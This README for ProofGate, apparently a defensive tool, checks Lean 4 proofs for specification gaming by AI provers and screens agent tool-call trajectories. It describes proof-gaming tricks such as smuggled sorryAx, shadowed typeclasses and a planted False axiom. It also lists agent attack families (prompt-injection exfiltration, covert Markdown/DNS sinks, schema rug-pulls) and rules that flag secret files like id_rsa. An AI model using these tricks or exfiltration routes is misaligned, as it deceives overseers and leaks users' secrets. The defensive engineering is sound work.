# ProofGate v2.14.5 — Six-Layer Formal Verification & Multi-Step AI Agent Trajectory Security Suite

**Zero-Dependency Python 3.10+ Stdlib · MIT License · Machine-Checked in Pure-Init Lean 4 (`--trust=0`) · `0.00 USD` Runtime Cost**

`ProofGate` (`v2.14.5`) is an offline, deterministic verification and security gate engineered to close two structural failure classes in autonomous AI coding, theorem-proving, and tool-using agents:

1. **Formal Specification Gaming & False-Green Completions (Layers 1–5):** Open-weight and frontier provers routinely pass plain compiler exit-code checks (`lean rc=0` or additive rubric thresholds) while deleting specifications, mutating theorem conclusions, shadowing core arithmetic typeclasses (`[Add Nat]`, `[Dvd Int]`), smuggling `Lean.ofReduceBool` (`native_decide`) or `sorryAx` inside `exfalso` branches, or submitting vacuous/tautological theorems.
2. **Multi-Step Autonomous Trajectory Exploits (Layer 6):** Memoryless single-step guardrails inspect each tool call in isolation and are structurally blind to multi-step *Lethal Trifecta* exfiltration, cross-subagent scratchpad taint laundering, covert Markdown-image/DNS sinks, Biba confused-deputy `.github/workflows` / IAM mutations, mid-session MCP tool-description rug-pulls, and capability escalation.

Every core gate in `ProofGate` runs purely on the Python 3.10+ standard library (`0` mandatory third-party packages, `0.00 USD` inference overhead), emits GitHub Code Scanning / VS Code compatible **SARIF v2.1.0** (`PG-LEAN-*`, `PG-DIFF-*`, `PG-AST-*`, `PG-EVAL-*`, `PG-TRAJ-*`) plus **RFC 8785 JCS + RFC 6962 Merkle** cryptographic receipts, and is backed by **56 machine-checked public theorems** (`0` `sorryAx`, `0` custom axioms) in Pure-Init Lean 4.

---

## Lean 4.37+ Verification Boundary: Official `lake check --paranoid` / `lake comparator` + Narrow Policy Layer

> **For Lean 4.37+ kernel soundness and statement comparison, use the official Lean toolchain (`lake check --paranoid` and `lake comparator --paranoid`).** `check-kernel` and `diff-lean` are **deprecated** for Lean 4.37+. `check-lean` / `check-spec-diff-v4` should be used **only as a companion source/execution policy layer** — never as a standalone soundness verifier.

Starting with Lean `4.37`, the official toolchain ships **`lake check --paranoid`** (6 independent kernel checkers: `Lean default`, `Lean paranoid`, `lean4lean`, `nanoda`, `con-leche`, `con-ron` + built-in axiom auditing + `bwrap` sandboxing) and **`lake comparator --paranoid`** (kernel-level challenge-vs-solution statement and axiom comparison).

Across our 13-scenario live benchmark on `leanprover/lean4:v4.37.0-rc1` (and confirmed on `v4.37.1`; see [`docs/LEAN_437_BENCHMARK.md`](docs/LEAN_437_BENCHMARK.md)):

- **Superseded / Deprecated (`check-kernel`, `diff-lean`, standalone `check-lean`):** `check-kernel` passed `karakter` (a `0 = 1` exploit via `axiom gizli : False` between `Char := '"'` literals), crashed with `-M 1024` OOM on the valid Mathlib file `saglam`, and passed T06–T09 (`KERNEL_REPLAY_ACCEPT`). `diff-lean` passed T06–T09 (`DIFF_EQUIV_ACCEPT`). `check-lean --no-print-axioms` missed `acik17305`, and `--strict --compile` missed multi-line `@[inline, command_elab]` in `nitelik`.
- **Genuine Companion Value-Add (source/execution policy on T06–T09):** Because `lake check --paranoid` and `lake comparator --paranoid` inspect exported kernel terms (`leanexport`) rather than runtime codegen attributes, compiler flags, or specification vacuity, both return `accepted` (6/6 kernels `success`, `bwrap` enabled) on **`@[implemented_by]` (T06)**, **`@[extern]` (T07)**, **`set_option warningAsError false` / `autoImplicit true` (T08)**, and **vacuous hypotheses `n < 0 -> n = 999` (T09)**. `proofgate check-lean` rejects all four on the audited file (and `check-spec-diff-v4` rejects T06–T08). **Transitive `import` scanning (`--scan-imports`):** Pass `--scan-imports` (optional `--project-root`, `--max-import-depth`, `--max-import-files`, `--require-all-imports-resolved`) to walk transitive `import` modules in the local workspace with fail-closed symlink/traversal confinement and multi-file SARIF v2.1.0 locations. Without `--scan-imports`, `check-lean` scans only the single passed file. **Remaining scope limit:** precompiled `.olean`-only external dependencies (`Init`, `Std`, `Lean`, `Mathlib`, etc.) are listed in `external_imports` and are not source-scanned.

```bash
# 1. Authoritative kernel soundness & statement equivalence (Lean 4.37+):
lake check --paranoid
lake comparator --paranoid --config=comparator.json --json

# 2. Optional companion source/execution policy screen (T06-T09 + local transitive imports):
proofgate check-lean --no-print-axioms --scan-imports Solution.lean
```

Non-Lean modules in this repository (`check-ast`, `check-trajectory`, and receipt/SARIF utilities) are unaffected.
---

## Disambiguation & Prior Art

Four independent projects currently share the `ProofGate` name; this repository is distinct from the other three:

| Project | Domain & Technical Scope | Distribution |
|---|---|---|
| **`ProofGate` (this repository, `alpalbayrak91-boop/proofgate`)** | Deterministic, zero-dependency Python 3.10+ Lean 4 source/execution policy (`check-lean --scan-imports`, `check-olean-policy` with `Lean.collectAxioms` `T0` + `isUnsafe`/`implemented_by`/`extern`, `PG-OLEAN-001..003` SARIF v2.1.0), zero-binary stdlib LRAT & finite-orbit certification (`check-lrat`, `check-orbit`), AST/trajectory gates, and RFC 8785 JCS / RFC 6962 Merkle receipts | `git+https://github.com/alpalbayrak91-boop/proofgate@v2.14.5` (planned standalone Lean-only PyPI split: `proofgate-lean` / `lean-proofgate`) |
| **Yang et al., *ProofGate* (ICML 2026 AI4Math Workshop, OpenReview `uMTF54muYL`, `edisonly1/proofgate`)** | Lean 4 corpus auditing (`audit-corpus`) combining `#print axioms` (`Lean.ofReduceBool`/`Lean.trustCompiler`), tactic linter, negation probe, and SBERT semantic alignment (`Faithful-Pass`) | GitHub (`pip install -e .`) |
| **`proofgate` on PyPI (`proofgate.xyz`, `ProofGate/proofgate-python`)** | Unrelated domain: blockchain transaction guardrails for AI agent wallets (`from proofgate import ProofGate`) | PyPI package `proofgate` (unrelated blockchain package — do not install for Lean 4) |
| **`proofgate-runtime` on PyPI (`gamAI`)** | Unrelated domain: general AI agent claim verification and Ed25519 receipt runtime (not Lean 4) | PyPI package `proofgate-runtime` (unrelated agent runtime) |

---

## Installation

Install ProofGate from this repository:

```bash
pip install "proofgate @ git+https://github.com/alpalbayrak91-boop/proofgate@v2.14.5"   # pinned release tag
pip install "proofgate @ git+https://github.com/alpalbayrak91-boop/proofgate"
pip install "proofgate[mcp] @ git+https://github.com/alpalbayrak91-boop/proofgate"   # with the optional MCP server
```

> **ProofGate is not on PyPI.** The `proofgate` package published there is an unrelated project, so a plain
> `pip install proofgate` installs someone else's code.

Install directly from a verified GitHub Release wheel or source archive (zero external Python dependencies, no `git` binary required inside minimal containers such as `python:3.12-slim`):

```bash
# Download release wheel + SHA256SUMS.txt, verify SHA-256, and install offline
curl -fsSLO https://github.com/alpalbayrak91-boop/proofgate/releases/download/v2.14.5/proofgate-2.14.5-py3-none-any.whl
curl -fsSLO https://github.com/alpalbayrak91-boop/proofgate/releases/download/v2.14.5/SHA256SUMS.txt
grep 'proofgate-2.14.5-py3-none-any.whl' SHA256SUMS.txt | sha256sum -c -
pip install --no-deps ./proofgate-2.14.5-py3-none-any.whl
```

### Copy-Paste Quickstart: Compressed & Binary LRAT Streaming (`.cnf.gz` + `.blrat.xz`)

Verify single-member `.cnf.gz` + `.blrat.xz` UNSAT certificates in O(1) RAM from any empty directory outside the repository (`main` / `v2.14.6+`), with single-open `O_NOFOLLOW` SHA-256 input pinning, OASIS SARIF v2.1.0 output, and fail-closed `exit 2` on corrupted proofs or pin mismatches:

<!-- PROOFGATE_LRAT_QS_FIXTURES_START -->
```bash
# 1. Materialize deterministic 4-clause UNSAT demo.cnf.gz, valid demo.blrat.xz, and corrupted corrupt.blrat.xz
python3 -c "from pathlib import Path; Path('demo.cnf.gz').write_bytes(bytes.fromhex('1f8b08000000000002032b5048ce4b53305230e1320492065cba10ca504117ca03d3004eda55e126000000')); Path('demo.blrat.xz').write_bytes(bytes.fromhex('fd377a585a000004e6d6b4460200210116000000742fe5a3010017610a040002040064020400610c0500060800610e000a0c00009639762e9a34f460000130188e1bacec1fb6f37d010000000004595a')); Path('corrupt.blrat.xz').write_bytes(bytes.fromhex('fd377a585a000004e6d6b4460200210116000000742fe5a3010016610a040002040064020400610c0500060800610e000a000000ca47e3d3ea642cf900012f17810849b11fb6f37d010000000004595a'))"
```
<!-- PROOFGATE_LRAT_QS_FIXTURES_END -->

<!-- PROOFGATE_LRAT_QS_VERIFY_START -->
```bash
# 2. Verify .cnf.gz + .blrat.xz with SHA-256 pins -> VERIFIED JSON + demo-lrat.sarif (exit 0)
proofgate check-lrat   --cnf demo.cnf.gz   --proof demo.blrat.xz   --cnf-sha256 9209c99ae33fbc4400a617bb473ff2c3346bef383b125de3b5c47b2b72a18719   --proof-sha256 044ecfb8f13cd68bcf35264f4e145f5e942491d0b3f1eaf7f08e2fde268c4564   --require-pure-rup   --expected-add-steps 3   --format json   --sarif-out demo-lrat.sarif

# Emit OASIS SARIF v2.1.0 directly on stdout (exit 0)
proofgate check-lrat   --cnf demo.cnf.gz   --proof demo.blrat.xz   --cnf-sha256 9209c99ae33fbc4400a617bb473ff2c3346bef383b125de3b5c47b2b72a18719   --proof-sha256 044ecfb8f13cd68bcf35264f4e145f5e942491d0b3f1eaf7f08e2fde268c4564   --require-pure-rup   --expected-add-steps 3   --format sarif
```
<!-- PROOFGATE_LRAT_QS_VERIFY_END -->

Expected `VERIFIED` JSON fields (`exit 0`) and SARIF v2.1.0 contract:

```json
{
  "verdict": "VERIFIED",
  "verified": true,
  "reason": "LRAT_VERIFIED",
  "proof_format": "binary",
  "cnf_sha256": "9209c99ae33fbc4400a617bb473ff2c3346bef383b125de3b5c47b2b72a18719",
  "proof_sha256": "044ecfb8f13cd68bcf35264f4e145f5e942491d0b3f1eaf7f08e2fde268c4564",
  "add_steps": 3,
  "pure_rup_verified": true,
  "exit_code": 0
}
```

<!-- PROOFGATE_LRAT_QS_REJECT_START -->
```bash
# 3. Corrupted RUP step inside .blrat.xz fails closed -> REJECTED + corrupt-lrat.sarif (exit 2)
proofgate check-lrat   --cnf demo.cnf.gz   --proof corrupt.blrat.xz   --cnf-sha256 9209c99ae33fbc4400a617bb473ff2c3346bef383b125de3b5c47b2b72a18719   --proof-sha256 716ed32c618848675960ec8d8d4841ccac27fa8a9e837202f06c5dc2f7ab5524   --format json   --sarif-out corrupt-lrat.sarif

# 4. Tampered proof against pinned good --proof-sha256 fails closed before replay (exit 2)
proofgate check-lrat   --cnf demo.cnf.gz   --proof corrupt.blrat.xz   --cnf-sha256 9209c99ae33fbc4400a617bb473ff2c3346bef383b125de3b5c47b2b72a18719   --proof-sha256 044ecfb8f13cd68bcf35264f4e145f5e942491d0b3f1eaf7f08e2fde268c4564   --format json
```
<!-- PROOFGATE_LRAT_QS_REJECT_END -->

In GitHub Actions workflows (`main` or `v2.14.6+`), pass the same `.cnf.gz` + `.blrat.xz` paths and SHA-256 pins to the Composite Action (`mode: check-lrat`, `target`, `proof_path`, `cnf_sha256`, `proof_sha256`, `require_pure_rup`, `expected_add_steps`, `sarif_out`).

### GitHub Actions CI (Zero-Install Lean 4 Transitive Import Gate + SARIF)

Drop ProofGate into any Lean 4 repository without installing Lean or Python dependencies on the runner:

```yaml
- uses: alpalbayrak91-boop/proofgate@v2.14.5 # strict: "true" default; no_print_axioms exempts #print axioms only
  with:
    mode: check-lean
    target: Solution.lean
    scan_imports: "true"
    no_print_axioms: "true"
    format: sarif
    sarif_out: proofgate.sarif
```

---

## 5-Repository Verifiable Agent Stack Quickstart (For Grant & Technical Reviewers)

Run a deterministic **10-step autonomous AI R&D / coding agent episode** across all five zero-dependency verification layers in `< 0.5 seconds` (`~22 ms`, `0` external packages, `0` network calls) and verify the unified **RFC 8785 JCS + RFC 6962 Merkle** transparency bundle (`docs/VERIFIABLE_AGENT_STACK_ARCHITECTURE.md`):

```bash
python3 examples/verifiable_agent_stack_e2e.py              # Human-readable 10-step audit & Merkle report
python3 examples/verifiable_agent_stack_e2e.py --json       # Canonical JSON transparency bundle + SARIF v2.1.0 summary
python3 examples/verifiable_agent_stack_e2e.py --selftest   # Fast deterministic invariant self-check (exit 0)
```

- **Layer 1 — Pre-Execution Supply-Chain Gate ([`wheelcap` v2.0.0](https://github.com/alpalbayrak91-boop/wheelcap)):** Differential Git-to-`.whl` capability verifier (`ALLOW` clean wheel; `BLOCK` `.pth` auto-exec + AST-folded `os.environ` exfiltration).
- **Layer 2 — Upstream MCP/API Drift Gate ([`drift-watch` v4.0.0 protocol](https://github.com/alpalbayrak91-boop/drift-watch)):** Modular Weyl polling + two-probe corroboration + Page-CUSUM (`ALLOW` transient 1-tick HTTP `429`; `QUARANTINE` silent MCP contract mutation).
- **Layer 3 — Bitemporal Belief & Anti-Crowding Memory ([`temporal-gaba-memory` v1.0.0](https://github.com/alpalbayrak91-boop/temporal-gaba-memory)):** 2D `[valid, tx)` AGM `revise_split` + Chernoff over-fetch (`StaleTrap@1 = 0.00%` on revoked partner policy under `m = 15` stale v1 paraphrases).
- **Layer 4 — Lookahead & Contamination Gate ([`leakspec-cli` v2.7.0](https://github.com/alpalbayrak91-boop/leakspec-cli)):** Lopez de Prado post-horizon purged `CPCV(6, 2)` (`LS-CPCV-001`) + 8-byte Pigeonhole `SimHash64` benchmark-contamination screening.
- **Layer 5 — Stateful DIFC, HMAC Macaroons & Lean 4 Gate ([`proofgate` v2.14.5](https://github.com/alpalbayrak91-boop/proofgate)):** Live `evaluate_trajectory(...)` with server-held HMAC keys blocking indirect prompt-injection exfiltration (`PG-TRAJ-001..003`) and `sorryAx`/`native_decide` proof gaming (`PG-LEAN-001..006`).
- **Formal Math Companion ([`erdos642-ces` — `PALOMAR-2026-11-26-000062`](https://github.com/alpalbayrak91-boop/erdos642-ces)):** Machine-checked Lean 4 proof of the Chen–Erdős–Staton graph bound verified by `Lean`, `NanoDa`, and `con-ron` in the Palomar Registry.

---

## Cryptographic Kernel Receipts (4-Command Quickstart)

Bind a Lean 4 kernel replay to a specific source file with an offline **Ed25519** signature (Python 3.10+ stdlib + OpenSSL 3.x, zero extra Python packages) and emit GitHub Code Scanning **SARIF v2.1.0** (`PG-SIGN-001..005`, `PG-RCPT-001..003`, `PG-KERN-001`):

```bash
# 0. Minimal Lean 4 file with axiom audit (Step 2 requires Lean 4 + leanchecker on PATH)
printf 'set_option autoImplicit false\ntheorem demo (n : Nat) : n + 0 = n := by rfl\n#print axioms demo\n' > Proof.lean

# 1. Generate an Ed25519 keypair (private key written atomically with mode 0600)
proofgate keygen --priv-out keys/ci.key --pub-out keys/ci.pub

# 2. Replay the Lean 4 file with explicit --jobs and --timeout and write a receipt
proofgate check-kernel Proof.lean --require-toolchain --jobs 1 --timeout 120 --receipt-out Proof.receipt.json

# 3. Sign the domain-separated canonical JSON receipt
proofgate sign-receipt Proof.receipt.json --privkey keys/ci.key --out Proof.receipt.signed.json

# 4. Enforce static + signed kernel receipt binding in CI (JSON or SARIF v2.1.0)
proofgate check-lean Proof.lean --receipt Proof.receipt.signed.json --pubkey keys/ci.pub --require-signed-receipt --format sarif --sarif-out proofgate.sarif
```

> **`check-lean` on its own is a static gate; it does not run Lean.** A file can pass it and still not compile:
> `theorem t (n : Nat) : n + 0 = n + 1 := by rfl` passes the static checks. Such a result is reported as
> `STATIC_ACCEPT_NOT_COMPILED` with `"kernel_checked": false`. `QED_ACCEPT` is only used when Lean accepted the file
> (`--compile`) or a kernel receipt was verified (`--receipt`).

### Lean 4.37.1 + `leanchecker` Prerequisites & Direct `.olean` Replay

`proofgate check-kernel --require-toolchain` requires matching Lean 4 (`lean`) and C++ `leanchecker` binaries on `PATH` (or under `~/.elan/toolchains/`). On a clean Linux `x86_64` host or container without `elan`:

```bash
# Option A: install Lean 4.37.1 (includes lean + leanchecker) via elan
curl -sSf https://raw.githubusercontent.com/leanprover/elan/master/elan-init.sh | sh -s -- -y --default-toolchain leanprover/lean4:v4.37.1
export PATH="/root/.elan/bin:/usr/local/bin:/usr/bin:/bin"

# Option B: minimal container without curl/elan (Python + zstandard + official release tarball)
pip install zstandard
python3 -c "import tarfile, urllib.request, zstandard; r = urllib.request.urlopen('https://github.com/leanprover/lean4/releases/download/v4.37.1/lean-4.37.1-linux.tar.zst'); tarfile.open(fileobj=zstandard.ZstdDecompressor().stream_reader(r), mode='r|').extractall('/opt/lean4')"
export PATH="/opt/lean4/lean-4.37.1-linux/bin:/usr/local/bin:/usr/bin:/bin"

lean --version
```

Verify both a valid `.lean` file and a precompiled `.olean` artifact directly with C++ `leanchecker` (tampering with `.olean` bytes fails closed with `REJECT` / `REJECT_LEANCHECKER_REPLAY` and exit code `1`):

```bash
# Compile Proof.lean with --trust=0 and verify the resulting .olean directly (ACCEPT, RC=0)
lean --trust=0 -DwarningAsError=true -o Proof.olean Proof.lean
proofgate check-kernel Proof.olean --require-toolchain --format json
# Audit and RFC-6962 seal a precompiled .olean with policy + fail-closed leanchecker replay
proofgate check-olean-policy Proof.olean --no-compile --format json
# Enforce a shared monotonic wall-clock budget across all modules and subprocesses (kills process groups on timeout)
proofgate check-olean-policy Proof.olean --no-compile --total-timeout-sec 30 --format json

# Flip a byte in the compiled .olean and re-verify (REJECT / REJECT_LEANCHECKER_REPLAY, RC=1, zero Traceback)
python3 -c "from pathlib import Path; p = Path('Proof.olean'); b = bytearray(p.read_bytes()); b[1024] ^= 0xFF; p.write_bytes(b)"
proofgate check-kernel Proof.olean --require-toolchain --format json
```

### Pre-Proof Counterexample & Data-Snapshot Gate (`check-preproof`)

```bash
# Built-in 3-state demo (Erdos #11, Erdos #787, OEIS A403678)
proofgate check-preproof --demo --sarif-out precheck.sarif
proofgate check-preproof --demo --check oeis --strict-unverifiable --sarif-out precheck-strict.sarif

# Verify your own local OEIS JSON snapshot
printf '{"A000045": [0, 1, 1, 2, 3, 5, 8]}\n' > oeis_local.json
proofgate check-preproof --oeis-snapshot oeis_local.json --oeis-id A000045 --expected-prefix 0,1,1,2,3,5 --snapshot-label "OEIS-2026-01" --sarif-out oeis-precheck.sarif

# Generate and replay-verify a v2 receipt bundle (`proofgate.precheck.v2`)
python3 -c "import json; from proofgate import precheck_v2 as pv2; print(json.dumps({'receipts': [pv2.run_erdos11_small_odd_check(n_max=51).to_dict()]}, indent=2))" > precheck_v2_bundle.json
proofgate check-preproof --verify-bundle precheck_v2_bundle.json --sarif-out precheck-v2.sarif                     # RC=0 (BUNDLE_VERIFIED, OASIS SARIF 2.1.0)
proofgate check-preproof --verify-bundle precheck_v2_bundle.json --kural3-zero-chr36 --sarif-out precheck-v2-k3.sarif  # RC=0 (zero chr(36), OASIS SARIF 2.1.0)

# Tamper a receipt hash and re-verify (fail-closed: RC=2, RECEIPT_VERIFICATION_REJECTED, no SARIF written)
python3 -c "import json; from pathlib import Path; p=Path('precheck_v2_bundle.json'); d=json.loads(p.read_text()); d['receipts'][0]['stdout_sha256']='0'*64; p.write_text(json.dumps(d, indent=2))"
proofgate check-preproof --verify-bundle precheck_v2_bundle.json --sarif-out tampered.sarif                        # RC=2, tampered.sarif not created
```

> **Exit codes for `--verify-bundle`:** `0` = all receipts verified with no counterexample, `1` = bundle verified and contains a confirmed counterexample, `2` = malformed/tampered/rejected bundle (no SARIF file written). Note that `--demo` emits legacy `proofgate.precheck.v1` receipts and is intentionally rejected by `--verify-bundle` with `BAD_SCHEMA_VERSION` (`RC=2`).

### Zero-Binary LRAT Verifier & Finite Orbit Exhaustion Gate (`check-lrat` & `check-orbit`)

Verify standalone DIMACS `.cnf` + `.lrat` UNSAT certificates in pure Python 3.10+ stdlib (`proofgate check-lrat` / `python3 -m proofgate.lrat_checker` — RUP, Kissat BVA extension-variable RAT, deletion tracking, single-open `O_NOFOLLOW` SHA-256 pinning, and SARIF v2.1.0 export with zero C binaries), or verify symmetry-reduced finite orbit exhaustion receipts (`proofgate check-orbit`) up to `UPSTREAM_AND_POLICY_VERIFIED`:

```bash
# Zero-setup built-in LRAT verifier self-test (Pure-RUP, RAT/BVA, and tamper rejections)
proofgate check-lrat --self-test

# Verify a standalone DIMACS CNF + LRAT proof with Pure-RUP and exact add-step policy
proofgate check-lrat \
  --cnf examples/builtin_lrat_quickstart/c4_missing_orbit.cnf \
  --proof examples/builtin_lrat_quickstart/c4_missing_orbit.lrat \
  --require-pure-rup --expected-add-steps 9

# Zero-binary end-to-end C4 orbit receipt + live builtin-lrat + trusted upstream pin
proofgate check-orbit --verify \
  --receipt examples/builtin_lrat_quickstart/c4_orbit_builtin_lrat_receipt.json \
  --adapter examples/builtin_lrat_quickstart/c4_orbit_adapter.py \
  --cnf examples/builtin_lrat_quickstart/c4_missing_orbit.cnf \
  --proof examples/builtin_lrat_quickstart/c4_missing_orbit.lrat \
  --require-pure-rup --expected-add-steps 9 \
  --upstream-artifact examples/builtin_lrat_quickstart/c4_upstream_anchor.json

# Built-in C4 orbit self-test, v2.2 schema check, and bounded adapter replay
proofgate check-orbit --self-test
proofgate check-orbit --validate-schema --receipt examples/orbit_exhaustion_e643/e643_c0_a00_ref05_receipt.json
proofgate check-orbit --verify --receipt examples/orbit_exhaustion_e643/e643_c0_a00_ref05_receipt.json --adapter examples/orbit_exhaustion_e643/e643_c0_a00_adapter.py --replay-from-adapter
```

> **Trust Boundary:** A verified DRAT/LRAT `completeness_certificate` proves only that the bound DIMACS CNF (`cnf_sha256`) is UNSAT; it does not prove semantic encoding faithfulness. `qed_accept_allowed` remains `false` until independent semantic encoding verification is completed.

---

## Six-Layer Verification Architecture (`proofgate` v2.0.0)

| Layer | Modules & CLI / MCP Entrypoints | Threat Class Closed | Mathematical / Standards Grounding |
| :--- | :--- | :--- | :--- |
| **Layer 1: Lean 4 Kernel, Lexer, Vacuity & Substance Gate** | `proofgate.lean_gate`, `proofgate.leanchecker_bridge`, `proofgate.substance_linter` (`check-lean`, `check-kernel`, `check-substance`) | `sorry`/`admit`, `s!"..."` interpolation evasion, Trojan BiDi/Tag Unicode, `debug.skipKernelTC`, `Meta.mkSorry`, `addDecl` axiom smuggling, `native_decide` (`Lean.ofReduceBool`), contradictory hypotheses (`x < 0` and `x > 5`), and binderless `decide`/unfold/tautology filler (`PG-LEAN-001..018`). | Lean 4 `--trust=0` + official C++ `leanchecker` `.olean` replay; Boucher et al. (2022) Trojan Source defense. |
| **Layer 2: Specification-Diff & Reward-Hacking Gate** | `proofgate.diff_gate`, `proofgate.spec_diff_reward_hack_gate` (`diff-lean`, `proofgate_audit_spec_diff`) | Dropped public theorems, alpha-inequivalent binder/conclusion rewrites, target `def`/`abbrev` body stubbing, concrete local typeclass shadowing (`[Add Nat]`, `(inst : Dvd Int)`), and unapproved `#print axioms` entries (`PG-DIFF-001..003`). | Alpha-canonical De Bruijn-style binder normalization + SafeVerify kernel axiom whitelisting (`propext`, `Classical.choice`, `Quot.sound`). |
| **Layer 3: Deterministic Python AST Sandbox Gate** | `proofgate.ast_gate` (`check-ast`) | Sandboxed operator escapes via `os`/`subprocess`/`socket`/`ctypes`/`urllib` imports, `eval`/`exec`/`__import__`/`getattr`, dunder MRO traversal (`__subclasses__`), unbounded `while True` DoS, oversize `range(...)`, and constant-return stub spoofing (`PG-AST-001..007`). | Static `ast.parse` structural verification with exact UTF-8 to UTF-16 span mapping. |
| **Layer 4: Cryptographic Provenance & Transparency Logs** | `proofgate.muhur_rfc6962`, `proofgate.slsa_provenance`, `proofgate.sarif_export` (`merkle-root`, `slsa-attest`) | Mutable audit logs, JSON key-ordering/float hash drift, DSSE concatenation boundary ambiguity, and unsigned build/trajectory artifacts. | **RFC 8785** (JCS), **RFC 6962** (`0x00` leaf / `0x01` node SHA-256 Merkle inclusion & consistency proofs), **in-toto SLSA v1.0** + **DSSEv1 PAE**, **SARIF v2.1.0**. |
| **Layer 5: Non-Compensatory Fleet Evaluator** | `proofgate.agent_eval` (`eval-agents`) | *Linear Compensation Paradox* (high formatting/prose scores masking P0 fabricated files or trivial proofs), small-sample pass-rate inflation, and sequential quality drift (`PG-EVAL-001..005`). | Lexicographic 4-gate / 6-tier lattices, **Wilson (1927)** 95% lower confidence bound, **Page (1954)** upward CUSUM quarantine, JUnit XML & Promptfoo v3 export. |
| **Layer 6: Multi-Step Trajectory DIFC, Macaroons & Schema Epoch Firewall** | `proofgate.trajectory_difc_gate`, `proofgate.goose_mcp_stdio`, `proofgate.mcp_server` (`check-trajectory`, `check_trajectory_difc`) | Multi-step *Lethal Trifecta* exfiltration, 4-hop scratchpad taint laundering across context resets, covert Markdown-image/DNS sinks, Biba confused-deputy CI/IAM/deploy writes, mid-trajectory MCP tool-schema rug-pulls, Macaroon caveat stripping/path escape, and horizon budget salami-slicing (`PG-TRAJ-001..005`). | **Denning (1976)** & **Myers–Liskov (1997)** DIFC lattice, **Biba (1977)** integrity meet, **Birgisson et al. (2014)** HMAC-SHA256 Macaroons, **Debenedetti et al. (2025)** CaMeL. |

---

## Layer 6 Deep Dive: Stateful Trajectory DIFC + Macaroons (`PG-TRAJ-001` .. `PG-TRAJ-005`)

Single-step pre-tool guardrails evaluate a predicate `P(step_i)` with zero memory of `step_0 .. step_{i-1}`. `ProofGate` Layer 6 (`proofgate.trajectory_difc_gate.TrajectoryDIFCGate`) maintains a formally verified product security state across the entire execution graph — including intermediate `scratchpad://` / local artifact storage channels that persist across sub-agent `context_isolation_reset` boundaries:

- **Secrecy Join-Semilattice (`secrecy_tags` under set union `∪`):** Tracks `SECRET_ENV`, `CREDENTIAL_STORE`, `PRIVATE_REPO`, `PII_RECORD`, `FINANCIAL_LEDGER`, and extensible custom domain tags, plus automatic path-based taint inference on `.env*`, `id_rsa`, `id_ed25519`, `.aws/credentials`, and `.npmrc`.
- **Biba Integrity Total Order (`IntegrityLevel` under meet `min`):**
  `UNTRUSTED_EXTERNAL (0) < VERIFIED_TOOL (1) < USER_EXPLICIT (2) < TRUSTED_SYSTEM (3)`.
- **Cryptographic Macaroon Capability Attenuation (`MacaroonToken`):** Minted with `HMAC-SHA256` over `(identifier, nonce, root_scopes)`. Any holder can attenuate offline without the root key via `sig_{k+1} = HMAC-SHA256(sig_k, JCS(caveat_k))` across `scopes_subset`, `allowed_tools`, POSIX-normalized `path_prefixes` (blocking `../../` traversal), `domain_allowlist` (blocking suffix spoofing), `max_calls`, and `read_only`. Unknown caveat types and ancestor token rollbacks fail closed.
- **Deterministic Layer 6 Rules:**
  - `PG-TRAJ-001` (`LETHAL_TRIFECTA_EXFIL`): Blocks external network/covert sinks (`http_post`, `webhook_send`, `email_send`, `dns_lookup_untrusted`, `markdown_external_image`, `git_push_public`) whenever `secrecy_tags` is non-empty and `integrity_level <= UNTRUSTED_EXTERNAL`, unless accompanied by a fresh, single-use HMAC-SHA256 human declassification endorsement bound to `(trajectory_id, step_index, action_kind, sink_target, secrecy_tags_hash, nonce)`.
  - `PG-TRAJ-002` (`BIBA_CONFUSED_DEPUTY_MUTATION`): Blocks high-integrity mutations (`shell_exec`, `ci_workflow_write` including `.github/workflows/*.yml`, `iam_policy_update`, `payment_transfer`, `production_deploy`) whenever `integrity_level < USER_EXPLICIT` unless covered by a step-scoped human Biba endorsement.
  - `PG-TRAJ-003` (`MACAROON_CAPABILITY_VIOLATION`): Rejects tampered Macaroon HMAC chains, caveat-stripping rollbacks, scope escalations, or contextual caveat violations.
  - `PG-TRAJ-004` (`MID_TRAJECTORY_SCHEMA_RUGPULL`): Pins the RFC 8785 JCS SHA-256 digest of every tool descriptor on first registration and blocks mid-session schema/prompt drift unless accompanied by a `TRUSTED_SYSTEM` strictly increasing `schema_epoch` bump.
  - `PG-TRAJ-005` (`KNAPSACK_HORIZON_BUDGET_EXCEEDED`): Enforces multi-dimensional cumulative trajectory budgets (`risk_score`, `external_bytes`, `tool_calls`, plus custom dimensions) and rejects negative cost injection.

---

## Empirical Benchmarks

### 1. `AgentTrajectoryBench-120` — Multi-Step Trajectory Security (`bench/trajectory_difc_v0/`)

Evaluates `120` deterministic multi-step trajectories (`384` tool steps): `60` complex benign workflows (public web digests, user-explicit private-repo CI updates, valid human-endorsed declassifications, human-endorsed Biba deployments, attenuated read-only sub-agents, and `TRUSTED_SYSTEM` schema epoch upgrades) and `60` adversarial multi-step attacks across 6 attack families (`10` variants each).

| Verifier Architecture | Adversarial Caught (`TP / 60`) | Attack TPR (Wilson 95% CI) | Benign False Alarms (`FP / 60`) | Benign FPR (Wilson 95% CI) | P50 Latency (`us`) | P99 Latency (`us`) | Throughput (`traj/s`) |
| :--- | ---: | ---: | ---: | ---: | ---: | ---: | ---: |
| Stateless Single-Step Filter Baseline | `4 / 60` | `6.67%` `[2.62%, 15.93%]` | `0 / 60` | `0.00%` `[0.00%, 6.02%]` | `89.19` | `1,805.64` | `7,065.2` |
| **ProofGate v2.0.0 `TrajectoryDIFCGate`** | **`60 / 60`** | **`100.00%`** `[93.98%, 100.00%]` | **`0 / 60`** | **`0.00%`** `[0.00%, 6.02%]` | `1,230.14` | `6,889.44` | `648.5` |

| Adversarial Attack Family (`N = 10` each) | Stateless Caught | ProofGate v2.0.0 Caught | Primary SARIF Rules |
| :--- | ---: | ---: | :--- |
| `A1_camel_indirect_prompt_injection_exfil` (incl. forged/wrong-sink/replayed endorsements) | `2 / 10` | **`10 / 10`** | `PG-TRAJ-001` |
| `A2_four_hop_scratchpad_taint_laundering` (across `context_isolation_reset` sub-agents) | `0 / 10` | **`10 / 10`** | `PG-TRAJ-001` |
| `A3_covert_markdown_and_dns_exfil` (`![beacon](https://...)` & subdomain DNS) | `0 / 10` | **`10 / 10`** | `PG-TRAJ-001` |
| `A4_biba_confused_deputy_mutation` (`.github/workflows`, shell, IAM, payment, deploy) | `2 / 10` | **`10 / 10`** | `PG-TRAJ-002` |
| `A5_mid_session_mcp_schema_rugpull` (mid-trajectory JCS tool-description drift) | `0 / 10` | **`10 / 10`** | `PG-TRAJ-004` |
